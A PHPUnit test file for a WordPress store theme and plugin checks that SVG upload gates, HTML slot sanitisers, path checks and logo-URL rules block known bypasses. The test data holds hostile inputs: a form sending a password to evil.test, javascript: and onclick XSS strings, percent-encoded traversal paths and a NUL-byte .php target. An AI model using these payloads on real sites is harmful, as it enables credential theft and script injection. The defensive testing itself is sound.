<?php
declare(strict_types=1);

use JaamStore\Setup\Enqueue;
use JaamStore\UI\Icons;
use JaamStore\UI\SlotHtml;
use JaamStoreCore\Media\SvgSanitizer;
use JaamStoreCore\Media\SvgUploadGate;
use PHPUnit\Framework\TestCase;

require_once __DIR__ . '/wp-stubs.php';
require_once __DIR__ . '/../../wp-content/plugins/jaamstore-core/src/Media/SvgSanitizer.php';
require_once __DIR__ . '/../../wp-content/plugins/jaamstore-core/src/Support/ErrorMessages.php';
require_once __DIR__ . '/../../wp-content/plugins/jaamstore-core/src/Media/SvgUploadGate.php';
require_once __DIR__ . '/../../wp-content/themes/jaamstore/inc/UI/Icons.php';
require_once __DIR__ . '/../../wp-content/themes/jaamstore/inc/UI/SlotHtml.php';
require_once __DIR__ . '/../../wp-content/themes/jaamstore/inc/Setup/Enqueue.php';
require_once __DIR__ . '/../../wp-content/themes/jaamstore/inc/Bootstrap.php';

if (!function_exists('get_current_user_id')) {
	function get_current_user_id(): int
	{
		return (int) ($GLOBALS['jaam_b_user_id'] ?? 0);
	}
}
if (!function_exists('get_post_mime_type')) {
	function get_post_mime_type(int $id): string|false
	{
		return $GLOBALS['jaam_test_mimes'][$id] ?? false;
	}
}
if (!function_exists('get_metadata_by_mid')) {
	/** Row stub: $GLOBALS['jaam_b_meta_rows'][type][mid] = meta_key. */
	function get_metadata_by_mid(string $meta_type, int $meta_id): object|false
	{
		$key = $GLOBALS['jaam_b_meta_rows'][$meta_type][$meta_id] ?? null;
		return null === $key ? false : (object) ['meta_key' => $key];
	}
}
if (!class_exists('WP_Block_Type_Registry')) {
	/** Registry stub: handles come from $GLOBALS['jaam_b_block_handles']. */
	class WP_Block_Type_Registry
	{
		private static ?self $instance = null;

		public static function get_instance(): self
		{
			return self::$instance ??= new self();
		}

		/** @return object[] */
		public function get_all_registered(): array
		{
			$handles = $GLOBALS['jaam_b_block_handles'] ?? [];
			return [] === $handles ? [] : [(object) [
				'style_handles' => $handles,
				'view_style_handles' => [],
				'script_handles' => $handles,
				'view_script_handles' => [],
			]];
		}
	}
}

/**
 * Fix round 2, agent B (security/components/Enqueue): adversarial
 * cells for audit-round-2 security S2-1..S2-10, merchant R1/R2/R3,
 * architect #2/#4. Each test names the bypass it locks shut.
 */
final class FixRound2BTest extends TestCase
{
	private const SELLER = ['jaam_upload_logo_svg', 'jaam_manage_storefront', 'upload_files'];
	private const ADMIN  = ['manage_options', 'upload_files'];
	private const VALID  = '<svg xmlns="http://www.w3.org/2000/svg" width="120" height="80" viewBox="0 0 120 80">'
		. '<rect width="120" height="80" fill="#FFD510"/></svg>';

	private string $dir;

	protected function setUp(): void
	{
		$this->dir = sys_get_temp_dir() . '/jaam-b-' . bin2hex(random_bytes(4));
		mkdir($this->dir);
		$GLOBALS['jaam_test_hooks'] = [];
		$GLOBALS['jaam_a_hooks'] = [];
		$GLOBALS['jaam_a_filters'] = [];
		$GLOBALS['jaam_a_caps'] = [];
		$GLOBALS['jaam_b_user_id'] = 0;
		$GLOBALS['jaam_b_block_handles'] = [];
		// 42 = SVG, 44 = parameterised SVG mime, 43 = raster.
		$GLOBALS['jaam_test_mimes'] = [
			42 => 'image/svg+xml',
			44 => 'image/svg+xml; charset=utf-8',
			43 => 'image/png',
		];
	}

	protected function tearDown(): void
	{
		$GLOBALS['jaam_b_user_id'] = 0;
		$GLOBALS['jaam_a_caps'] = [];
		$GLOBALS['jaam_a_filters'] = [];
		foreach (glob($this->dir . '/*') ?: [] as $file) {
			@chmod($file, 0644);
			unlink($file);
		}
		rmdir($this->dir);
	}

	// --- (1) SVG gate matrix width (S2-1/S2-2/S2-9/S2-10, merchant R2) ---

	public function testGateRegistersAddAndByMidHooksAndLateCustomizer(): void
	{
		SvgUploadGate::register();
		foreach (['add_post_metadata', 'update_post_metadata', 'add_term_metadata',
			'update_term_metadata', 'update_post_metadata_by_mid',
			'update_term_metadata_by_mid'] as $hook) {
			self::assertNotEmpty($GLOBALS['jaam_test_hooks'][$hook] ?? [], $hook);
		}
		// Customizer removal after register_controls (priority 10).
		$customize = $GLOBALS['jaam_a_hooks']['customize_register'] ?? [];
		self::assertNotEmpty($customize);
		self::assertSame(999, $customize[0][1], 'customize_register must run late');
		// Late-registered manager: control exists first, removal works.
		$manager = new class {
			/** @var string[] */
			public array $controls = ['custom_logo'];
			/** @var string[] */
			public array $settings = ['custom_logo'];
			public function remove_control(string $id): void
			{
				$this->controls = array_values(array_diff($this->controls, [$id]));
			}
			public function remove_setting(string $id): void
			{
				$this->settings = array_values(array_diff($this->settings, [$id]));
			}
		};
		($GLOBALS['jaam_test_hooks']['customize_register'][0])($manager);
		self::assertSame([], $manager->controls);
		self::assertSame([], $manager->settings);
	}

	public function testMetaGuardsScanArraysAndByMidOrder(): void
	{
		SvgUploadGate::register();
		$addPost = $GLOBALS['jaam_test_hooks']['add_post_metadata'][0];
		$addTerm = $GLOBALS['jaam_test_hooks']['add_term_metadata'][0];
		$byMidPost = $GLOBALS['jaam_test_hooks']['update_post_metadata_by_mid'][0];
		$byMidTerm = $GLOBALS['jaam_test_hooks']['update_term_metadata_by_mid'][0];

		// add_* path (fresh key) with scalar, array and nested values.
		self::assertFalse($addPost(null, 7, '_thumbnail_id', 42, true));
		self::assertFalse($addPost(null, 7, '_thumbnail_id', ['42'], true));
		self::assertFalse($addPost(null, 7, '_product_image_gallery', ['43', ['42']], true));
		self::assertFalse($addPost(null, 7, '_product_image_gallery', '43,42', true));
		self::assertFalse($addPost(null, 7, '_thumbnail_id', 44, true), 'parameterised mime');
		self::assertNull($addPost(null, 7, '_thumbnail_id', ['43'], true));
		self::assertNull($addPost(null, 7, '_price', ['42'], true), 'non-image meta untouched');
		self::assertFalse($addTerm(null, 7, 'thumbnail_id', [42], true));
		self::assertNull($addTerm(null, 7, 'thumbnail_id', 43, true));

		// by_mid order is (check, meta_id, value, key).
		self::assertFalse($byMidPost(null, 99, 42, '_thumbnail_id'));
		self::assertFalse($byMidPost(null, 99, ['43', '42'], '_product_image_gallery'));
		self::assertNull($byMidPost(null, 99, 43, '_thumbnail_id'));
		self::assertFalse($byMidTerm(null, 99, 42, 'thumbnail_id'));
		self::assertNull($byMidTerm(null, 99, 42, 'other_key'));

		// The normal by_mid call omits the key (WP default false = keep
		// the row's original key): the guard must resolve the original
		// key from the row. Live bypass found in fix-round-2
		// integration — explicit-key cells above never exercised it.
		$GLOBALS['jaam_b_meta_rows'] = [
			'post' => [99 => '_thumbnail_id', 98 => '_price'],
			'term' => [97 => 'thumbnail_id'],
		];
		self::assertFalse($byMidPost(null, 99, 42, false), 'by_mid default key, svg value');
		self::assertFalse($byMidPost(null, 99, [42], false), 'by_mid default key, array value');
		self::assertNull($byMidPost(null, 99, 43, false), 'by_mid default key, raster value');
		self::assertNull($byMidPost(null, 98, 42, false), 'by_mid non-image row untouched');
		self::assertFalse($byMidTerm(null, 97, 42, false), 'term by_mid default key');
		self::assertNull($byMidPost(null, 12345, 42, false), 'unresolvable row: WP fails it itself');
		$GLOBALS['jaam_b_meta_rows'] = [];
	}

	public function testMimeNormalisationEverywhere(): void
	{
		// Prefilter: parameterised/alias mime under a raster name.
		foreach (['image/svg+xml; charset=utf-8', 'image/svg', ' IMAGE/SVG+XML '] as $type) {
			$file = SvgUploadGate::reject_svg_upload(['name' => 'x.png', 'type' => $type]);
			self::assertNotEmpty($file['error'] ?? '', $type);
		}
		foreach (['x.svg ', 'x.SVG', 'x.svg.', 'x.png.svgz'] as $name) {
			$file = SvgUploadGate::reject_svg_upload(['name' => $name, 'type' => 'image/png']);
			self::assertNotEmpty($file['error'] ?? '', $name);
		}
		$ok = SvgUploadGate::reject_svg_upload(['name' => 'x.png', 'type' => 'image/png']);
		self::assertArrayNotHasKey('error', $ok);

		// Filetype: whitespace/case ext, parameterised type.
		foreach ([['ext' => ' svg', 'type' => 'image/png'],
			['ext' => 'SVG', 'type' => 'image/png'],
			['ext' => 'png', 'type' => 'image/svg+xml; charset=utf-8'],
			['ext' => 'png', 'type' => 'image/svg']] as $data) {
			$out = SvgUploadGate::reject_svg_filetype($data, null, 'x.png', []);
			self::assertFalse($out['ext'], json_encode($data));
			self::assertFalse($out['type'], json_encode($data));
		}

		// upload_mimes: key casing/whitespace and SVG value under any key.
		$mimes = SvgUploadGate::strip_svg_mimes([
			'SVG' => 'image/svg+xml', ' svg ' => 'image/svg+xml',
			'png' => 'image/png', 'logo' => 'image/svg+xml; charset=utf-8',
			'svgz' => 'application/octet-stream',
		]);
		self::assertSame(['png' => 'image/png'], $mimes);

		// Selection: parameterised/alias/empty mime fail closed in
		// product context; own logo still re-selectable; raster passes.
		foreach (['image/svg+xml; charset=utf-8', 'image/svg', ''] as $mime) {
			self::assertFalse(SvgUploadGate::authorize_selection(
				'product-image', $mime, 42, 42, self::ADMIN
			), $mime);
			self::assertTrue(SvgUploadGate::authorize_selection(
				'logo-field', $mime, 42, 42, self::SELLER
			), $mime);
		}
		self::assertTrue(SvgUploadGate::authorize_selection(
			'product-image', 'image/png; charset=binary', 43, 42, self::ADMIN
		));
	}

	public function testLogoUploadTrustRules(): void
	{
		$target = $this->dir . '/logo.svg';
		file_put_contents($target, 'PREVIOUS');
		$tmp = $this->dir . '/upload.tmp';
		file_put_contents($tmp, self::VALID);
		$file = ['name' => 'logo.svg', 'type' => 'image/svg+xml', 'tmp_name' => $tmp,
			'error' => UPLOAD_ERR_OK, 'size' => strlen(self::VALID)];
		$reader = static fn(string $path) => file_get_contents($path);

		// Reader seam without the explicit test flag is refused.
		$noFlag = SvgUploadGate::handle_logo_upload($file, self::ADMIN, $target, $reader);
		self::assertFalse($noFlag['ok']);
		self::assertSame('PREVIOUS', file_get_contents($target));

		// Target extension: never write SVG content to a .php path.
		$phpTarget = SvgUploadGate::handle_logo_upload(
			$file, self::ADMIN, $this->dir . '/evil.php', $reader, true
		);
		self::assertFalse($phpTarget['ok']);
		self::assertFileDoesNotExist($this->dir . '/evil.php');

		// Non-integer / mismatched size is refused, not ignored.
		$stringSize = $file;
		$stringSize['size'] = (string) strlen(self::VALID);
		self::assertFalse(SvgUploadGate::handle_logo_upload(
			$stringSize, self::ADMIN, $target, $reader, true
		)['ok']);
		$wrongSize = $file;
		$wrongSize['size'] = strlen(self::VALID) + 1;
		self::assertFalse(SvgUploadGate::handle_logo_upload(
			$wrongSize, self::ADMIN, $target, $reader, true
		)['ok']);
		self::assertSame('PREVIOUS', file_get_contents($target));

		// Logged-in user: caller-supplied caps cannot inflate. The
		// current user holds only upload_files, so admin caps passed
		// by the caller must not authorize.
		$GLOBALS['jaam_b_user_id'] = 5;
		$GLOBALS['jaam_a_caps'] = ['upload_files'];
		$inflated = SvgUploadGate::handle_logo_upload($file, self::ADMIN, $target, $reader, true);
		self::assertFalse($inflated['ok']);
		self::assertSame('PREVIOUS', file_get_contents($target));
		// Same user actually holding the seller caps succeeds even if
		// the caller passed an empty array.
		$GLOBALS['jaam_a_caps'] = self::SELLER;
		$derived = SvgUploadGate::handle_logo_upload($file, [], $target, $reader, true);
		self::assertTrue($derived['ok'], json_encode($derived));
		$GLOBALS['jaam_b_user_id'] = 0;

		// process_logo_svg is not a public API any more.
		$method = new ReflectionMethod(SvgUploadGate::class, 'process_logo_svg');
		self::assertTrue($method->isPrivate());
	}

	public function testDegradeStillRegistersDenyGateWithoutBreakingGuardOrder(): void
	{
		$core = (string) file_get_contents(
			__DIR__ . '/../../wp-content/plugins/jaamstore-core/jaamstore-core.php'
		);
		$deny = strpos($core, 'jaamstore_core_register_svg_deny_gate();');
		$multisite = strpos($core, 'is_multisite()', (int) $deny);
		$autoload = strpos($core, 'spl_autoload_register');
		$version = strpos($core, "define( 'JAAMSTORE_CORE_VERSION'");
		self::assertNotFalse($deny);
		self::assertLessThan($multisite, $deny, 'deny gate before guards');
		self::assertLessThan($autoload, $deny);
		self::assertLessThan($version, $deny);
		// Guard order itself unchanged: multisite < version < Woo < theme.
		$positions = [];
		foreach (['is_multisite()', "version_compare( PHP_VERSION, '8.4'",
			"class_exists( 'WooCommerce' )", 'jaamstore_core_theme_compatible'] as $needle) {
			$positions[] = strpos($core, $needle, (int) $deny);
		}
		$sorted = $positions;
		sort($sorted);
		self::assertSame($sorted, $positions);
		// Global functions are collision-guarded; child themes judged
		// by parent template.
		foreach (['jaamstore_core_can_see_notices', 'jaamstore_core_admin_notice',
			'jaamstore_core_theme_compatible'] as $fn) {
			self::assertStringContainsString("function_exists( '{$fn}' )", $core, $fn);
		}
		self::assertStringContainsString('get_template', $core);
	}

	// --- (2) Slot whitelist narrow (S2-3) -------------------------------

	public function testSlotNarrowingExternalFormPasswordProtocolRelativeFill(): void
	{
		$evil = '<form action="https://evil.test/collect" method="post">'
			. '<input type="password" name="p"><input type="hidden" name="h" value="x">'
			. '<input type="text" name="ok"></form>'
			. '<a href="//evil.test/x">link</a><img src="//evil.test/x.png" alt="">'
			. '<svg viewBox="0 0 24 24"><path d="M0 0" fill="url(https://evil.test/x)"/></svg>'
			. '<a href="/shop/">good</a>';
		$out = SlotHtml::sanitize($evil);
		self::assertStringNotContainsString('evil.test', $out);
		self::assertStringNotContainsString('password', $out);
		self::assertStringNotContainsString('hidden', $out);
		self::assertStringContainsString('name="ok"', $out, 'plain text input survives');
		self::assertStringContainsString('href="/shop/"', $out);
		self::assertStringContainsString('<form', $out, 'form kept, external action dropped');
		self::assertStringNotContainsString('action=', $out);

		// Same-site relative form action and fragment fill survive.
		// (Fix round 3, S3-4: a wp-admin action is no longer a good
		// case — slot forms cannot carry hidden nonce fields.)
		$good = SlotHtml::sanitize(
			'<form action="/shop/" method="get">'
			. '<input type="search" name="s"></form>'
			. '<svg viewBox="0 0 24 24"><path d="M0 0" fill="url(#grad)"/></svg>'
		);
		self::assertStringContainsString('action="/shop/"', $good);
		self::assertStringContainsString('fill="url(#grad)"', $good);

		// Protocol-relative form action is external too.
		$proto = SlotHtml::sanitize('<form action="//evil.test/x"><input type="text"></form>');
		self::assertStringNotContainsString('evil.test', $proto);
	}

	public function testSlotFallbackParsesAttributesWithoutSpace(): void
	{
		$fallback = new ReflectionMethod(SlotHtml::class, 'dom_filter');
		$fallback->setAccessible(true);
		// The S2-3 bypass: no whitespace before href/onclick.
		$out = $fallback->invoke(null,
			'<a class="x"href="javascript:alert(1)">t</a>'
			. '<button class="b"onclick="alert(2)">b</button>'
			. '<a href="/shop/">good</a><script>alert(3)</script>');
		self::assertStringNotContainsString('javascript:', $out);
		self::assertStringNotContainsString('onclick', $out);
		self::assertStringNotContainsString('<script', $out);
		self::assertStringContainsString('href="/shop/"', $out);
		// Narrowing applies on top of the fallback too (via sanitize
		// shape): password input parsed by DOM, dropped by narrow().
		$narrow = new ReflectionMethod(SlotHtml::class, 'narrow');
		$narrow->setAccessible(true);
		$out2 = $narrow->invoke(null, $fallback->invoke(null,
			'<form action="https://evil.test"><input type=password></form>'));
		self::assertStringNotContainsString('evil.test', $out2);
		self::assertStringNotContainsString('password', $out2);
	}

	// --- (3) write_atomically clamp/NUL/fsync (S2-4) --------------------

	public function testWriteAtomicallyModeClampAndInvalidTargets(): void
	{
		$target = $this->dir . '/logo.svg';
		file_put_contents($target, 'OLD');
		chmod($target, 0777);
		self::assertTrue(SvgSanitizer::write_atomically($target, self::VALID));
		clearstatcache();
		self::assertSame(0664, fileperms($target) & 0777, '0777 loses world-write/exec');

		chmod($target, 0600);
		self::assertTrue(SvgSanitizer::write_atomically($target, self::VALID));
		clearstatcache();
		self::assertSame(0644, fileperms($target) & 0777, '0600 becomes web-readable');

		chmod($target, 0664);
		self::assertTrue(SvgSanitizer::write_atomically($target, self::VALID));
		clearstatcache();
		self::assertSame(0664, fileperms($target) & 0777, 'deliberate group-write kept');

		// NUL target and directory target: false, no exception/warning.
		self::assertFalse(SvgSanitizer::write_atomically($target . "\0.php", self::VALID));
		self::assertFalse(SvgSanitizer::write_atomically($this->dir, self::VALID));
		self::assertStringContainsString('<svg', (string) file_get_contents($target));
	}

	// --- (4) logo_url restriction (S2-5) --------------------------------

	public function testLogoUrlPathAndOriginRestriction(): void
	{
		$brand = static fn(string $logo, string $home = 'https://good.test/'): string =>
			Icons::brand(['home_url' => $home, 'logo_url' => $logo, 'name' => 'جم']);

		foreach (['/wp-admin/admin-ajax.php?action=evil',
			'/wp-content/uploads/../../wp-admin/x.svg',
			'/wp-content/uploads/logo.svg?x=1',
			'/etc/passwd.svg',
			'/uploads/logo.php',
			'https://good.test:8443/uploads/logo.svg',
			'http://good.test/uploads/logo.svg',
			'https://good.test/wp-admin/admin-ajax.php?action=evil',
		] as $evil) {
			$out = $brand($evil);
			self::assertStringNotContainsString('<img', $out, $evil);
			self::assertStringNotContainsString('admin-ajax', $out, $evil);
		}
		foreach (['/uploads/logo.svg',
			'/wp-content/uploads/2026/12/logo.svg',
			'/shop/wp-content/uploads/logo.svg',
			'https://good.test/wp-content/uploads/logo.svg',
			'https://good.test:443/uploads/logo.svg',
		] as $good) {
			self::assertStringContainsString('<img', $brand($good), $good);
		}
	}

	// --- (5) Enqueue provenance/module/path/slug/deps/budget (S2-6) -----

	public function testSweepExactProvenanceGatewaySurvives(): void
	{
		// Gateway src containing the Woo blocks path under ITS folder,
		// and in its query: both survive.
		self::assertFalse(Enqueue::isBlockAsset('wc-blocks-gateway',
			'https://example.test/wp-content/plugins/my-gateway/woocommerce/assets/client/blocks/gw.js'));
		self::assertFalse(Enqueue::isBlockAsset('wc-blocks-gateway',
			'https://example.test/wp-content/plugins/my-gateway/gw.js?x=/wp-includes/blocks/'));
		self::assertFalse(Enqueue::isBlockAsset('my-gateway',
			'https://example.test/wp-content/plugins/my-gateway/assets/client/blocks/gw.js'));
		// Real provenance still removed, query or not.
		self::assertTrue(Enqueue::isBlockAsset('wc-blocks-style-cart',
			'https://example.test/wp-content/plugins/woocommerce/assets/client/blocks/cart.css?ver=1'));
		// Subdirectory install: provenance roots derive from
		// includes_url()/plugins_url() (fix round 3, WP-woo #5), so
		// model that install through the stub globals.
		$GLOBALS['jaam_test_includes_url'] = 'https://example.test/shop/wp-includes/';
		$GLOBALS['jaam_test_plugins_url'] = 'https://example.test/shop/wp-content/plugins/';
		self::assertTrue(Enqueue::isBlockAsset('wp-block-paragraph',
			'https://example.test/shop/wp-includes/blocks/paragraph/style.css'));
		unset($GLOBALS['jaam_test_includes_url'], $GLOBALS['jaam_test_plugins_url']);
		// Registry handle served from a gateway folder survives; the
		// same handle with no src (alias) or core src is removed.
		$GLOBALS['jaam_b_block_handles'] = ['gateway-block-thing'];
		self::assertFalse(Enqueue::isBlockAsset('gateway-block-thing',
			'https://example.test/wp-content/plugins/my-gateway/thing.js'));
		self::assertTrue(Enqueue::isBlockAsset('gateway-block-thing', null));
		self::assertTrue(Enqueue::isBlockAsset('gateway-block-thing',
			'https://example.test/wp-includes/blocks/thing.js'));
		// Hints: gateway hint survives, Woo/core hints strip.
		$kept = Enqueue::strip_block_resource_hints([
			'https://example.test/wp-content/plugins/my-gateway/wc-blocks-gw.js',
			'https://example.test/wp-content/plugins/my-gateway/gw.js?x=/wp-includes/js/dist/',
			'https://example.test/wp-content/plugins/woocommerce/assets/client/blocks/data.js',
			'https://example.test/wp-includes/js/dist/data.min.js',
		], 'prefetch');
		self::assertCount(2, $kept);
		self::assertStringContainsString('my-gateway', $kept[0]);
		self::assertStringContainsString('my-gateway', $kept[1]);
	}

	public function testModuleTagUnquotedAndSrcTypeString(): void
	{
		$unquoted = '<script type=text/javascript src="https://example.test/main.js"></script>';
		$out = Enqueue::module_tag($unquoted, 'jaamstore-main', 'x');
		self::assertSame(1, substr_count($out, 'type='), $out);
		self::assertStringContainsString('type="module"', $out);
		self::assertStringNotContainsString('text/javascript', $out);

		// type='x' inside the src value is data, not the attribute.
		$tricky = '<script src="https://example.test/main.js?type=\'x\'" defer></script>';
		$out2 = Enqueue::module_tag($tricky, 'jaamstore-main', 'x');
		self::assertStringContainsString("type='x'", $out2, 'src value untouched');
		self::assertStringContainsString('<script type="module" src=', $out2);

		// Bare script tag, uppercase, already-module idempotence.
		self::assertSame('<script type="module" src="x"></script>',
			Enqueue::module_tag('<script src="x"></script>', 'jaamstore-main', 'x'));
		$already = '<script type="module" src="x"></script>';
		self::assertSame($already, Enqueue::module_tag($already, 'jaamstore-main', 'x'));

		// A filter cannot module-ify jquery, by any route.
		$GLOBALS['jaam_a_filters'] = ['jaamstore_module_entries' => [
			'jquery' => 'assets/js/main.js',
			'wc-checkout' => 'assets/js/main.js',
			'ok-entry' => 'assets/js/ok.js',
		]];
		self::assertSame(['ok-entry' => 'assets/js/ok.js'], Enqueue::moduleEntries());
		$GLOBALS['jaam_a_filters'] = [];
		Enqueue::registerModuleHandle('jquery');
		$jqueryTag = '<script src="https://example.test/jquery.js"></script>';
		self::assertSame($jqueryTag, Enqueue::module_tag($jqueryTag, 'jquery', 'x'));
		self::assertNull(Enqueue::validateAssetEntry(
			['handle' => 'jquery', 'path' => 'assets/js/main.js', 'module' => true], 'js'
		));
	}

	public function testEnqueuePathSlugDepsAndBudget(): void
	{
		// Percent-encoded traversal rejects (decode-then-check).
		foreach (['assets/js/%2e%2e/%2e%2e/uploads/evil.js',
			'assets/js/%2E%2E/evil.js', 'assets%2fjs%2fevil.js',
			'assets/js/evil.js?x=1', 'assets/js/%252e%252e/evil.js'] as $bad) {
			self::assertNull(Enqueue::containedRelativePath($bad, 'js'), $bad);
			self::assertNull(Enqueue::validateAssetEntry($bad, 'js'), $bad);
		}
		// Slug collision pair from the audit.
		$a = Enqueue::validateAssetEntry('assets/a/b-c.js', 'js');
		$b = Enqueue::validateAssetEntry('assets/a-b/c.js', 'js');
		self::assertNotSame($a['handle'], $b['handle']);
		self::assertSame('jaamstore-assets-sa-sb--c', $a['handle']);
		self::assertSame('jaamstore-assets-sa--b-sc', $b['handle']);
		// Deps: block handles dropped, jquery kept, self/dup dropped.
		$entry = Enqueue::validateAssetEntry(
			['handle' => 'route-x', 'path' => 'assets/js/x.js',
				'deps' => ['jquery', 'wp-block-library', 'wc-blocks-checkout',
					'global-styles', 'route-x', 'jquery']],
			'js'
		);
		self::assertSame(['jquery'], $entry['deps']);
		// Budget guard: default home bundle fits its cap; doubling it
		// (what an extra-CSS filter would do) does not.
		$bundle = Enqueue::bundlePath('home');
		self::assertTrue(Enqueue::stylesheetsWithinBudget([$bundle], 'home'));
		self::assertFalse(Enqueue::stylesheetsWithinBudget([$bundle, $bundle], 'home'));
		self::assertSame(19456, Enqueue::stylesheetBudgetForRoute('home'));
		self::assertSame(15360, Enqueue::stylesheetBudgetForRoute('nope'));
		$code = (string) file_get_contents(
			__DIR__ . '/../../wp-content/themes/jaamstore/inc/Setup/Enqueue.php'
		);
		self::assertStringContainsString('$budgetUsed + $gzipBytes > $budgetCap', $code);
	}

	// --- (6) Sanitizer dimension caps (S2-7) -----------------------------

	public function testSanitizerDimensionCapsBeyondRoot(): void
	{
		$wrap = static fn(string $inner): string =>
			'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">' . $inner . '</svg>';
		foreach ([
			'<rect width="99999" height="10"/>',
			'<use href="#x" width="99999" height="10"/>',
			'<pattern id="p" width="99999" height="10"><rect width="9" height="9"/></pattern>',
			'<marker id="m" markerWidth="99999" markerHeight="10"><path d="M0 0"/></marker>',
			'<filter id="f" width="99999" height="10"><feGaussianBlur stdDeviation="2"/></filter>',
			'<circle cx="5" cy="5" r="99999"/>',
			'<g transform="scale(1e9)"><rect width="9" height="9"/></g>',
			'<g transform="matrix(1000 0 0 1 0 0)"><rect width="9" height="9"/></g>',
			'<rect width="0" height="10"/>',
			'<text font-size="99999">x</text>',
		] as $inner) {
			$result = SvgSanitizer::sanitize($wrap($inner));
			self::assertFalse($result['ok'], $inner);
		}
		self::assertFalse(SvgSanitizer::sanitize(
			'<svg xmlns="http://www.w3.org/2000/svg" width="0" viewBox="0 0 10 10"/>'
		)['ok'], 'root width=0');
		// Legit internal geometry still passes, comment mentioning
		// DOCTYPE is not a DOCTYPE.
		self::assertTrue(SvgSanitizer::sanitize($wrap(
			'<pattern id="p" width="20" height="20"><rect width="9" height="9"/></pattern>'
			. '<g transform="scale(2)"><rect width="9" height="9" rx="0"/></g>'
		))['ok']);
		self::assertTrue(SvgSanitizer::sanitize(
			'<!-- exported, no <!DOCTYPE here -->' . $wrap('<rect width="9" height="9"/>')
		)['ok']);
		self::assertFalse(SvgSanitizer::sanitize(
			'<!-- c --><!DOCTYPE svg>' . $wrap('<rect width="9" height="9"/>')
		)['ok'], 'real DOCTYPE after comment still rejects');
	}

	// --- (7) Money float exact decimal (S2-8) ----------------------------

	private function money(array $args): string
	{
		ob_start();
		include __DIR__ . '/../../wp-content/themes/jaamstore/template-parts/ui/money.php';
		return trim((string) ob_get_clean());
	}

	public function testMoneyFloatExactDecimalAndStringRulings(): void
	{
		// 0.4999999999 rounds DOWN (was pre-rounded to 0.500000 -> 1).
		self::assertStringContainsString('<b>۰</b>', $this->money(['amount' => 0.4999999999]));
		self::assertStringContainsString('<b>۱</b>', $this->money(['amount' => 0.5]));
		self::assertStringContainsString('<b>۱۵٬۰۰۰</b>', $this->money(['amount' => 15000.0]));
		self::assertStringContainsString('<b>۱۰۰</b>', $this->money(['amount' => 100.0]));
		// Large float: exact shortest decimal, half-up at the end.
		self::assertStringContainsString(
			'<b>۱۲۳٬۴۵۶٬۷۸۹٬۰۱۲٬۳۴۶</b>',
			$this->money(['amount' => 123456789012345.6])
		);
		// String rulings: .5 / 5. accepted, bad grouping corrupt,
		// leading zeros do not trip the length cap.
		self::assertStringContainsString('<b>۱</b>', $this->money(['amount' => '.5']));
		self::assertStringContainsString('<b>۵</b>', $this->money(['amount' => '5.']));
		self::assertSame('', $this->money(['amount' => '5,00,0']));
		self::assertStringContainsString('<b>۵٬۰۰۰</b>', $this->money(['amount' => '5,000']));
		self::assertStringContainsString('<b>۵</b>',
			$this->money(['amount' => str_repeat('0', 45) . '5']));
		self::assertSame('', $this->money(['amount' => '.']));
	}

	// --- (8) Degrade notice text + registrants (merchant R1, arch #4) ---

	public function testDegradeNoticeOperatorTextAndGatedServicesSurfaced(): void
	{
		\JaamStore\Bootstrap::register_core_dependent_service(
			'fix-round2-probe', static function (): void {
			}, 'سرویس آزمایشی'
		);
		\JaamStore\Bootstrap::register_core_dependent_service(
			'fix-round2-probe', static function (): void {
			}, 'سرویس آزمایشی'
		);
		$gated = \JaamStore\Bootstrap::gated_services();
		self::assertSame(
			1,
			count(array_keys($gated, 'fix-round2-probe', true)),
			'duplicate registrant recorded once'
		);

		// Operator (no activate_plugins): coordinate-with-admin text,
		// gated services named, no install order they cannot follow.
		$GLOBALS['jaam_a_caps'] = ['manage_woocommerce'];
		ob_start();
		\JaamStore\Bootstrap::degrade_notices();
		$operator = (string) ob_get_clean();
		self::assertStringContainsString('با مدیر فروشگاه هماهنگ کنید', $operator);
		self::assertStringNotContainsString('نصب و فعال کنید', $operator);
		// Fix round 3 (merchant N2): Persian label shown, slug not leaked.
		self::assertStringContainsString('سرویس آزمایشی', $operator);
		self::assertStringNotContainsString('fix-round2-probe', $operator);

		// Admin: the install instruction is theirs to follow.
		$GLOBALS['jaam_a_caps'] = ['activate_plugins'];
		ob_start();
		\JaamStore\Bootstrap::degrade_notices();
		$admin = (string) ob_get_clean();
		self::assertStringContainsString('نصب و فعال کنید', $admin);
		self::assertStringContainsString('سرویس آزمایشی', $admin);
	}
}
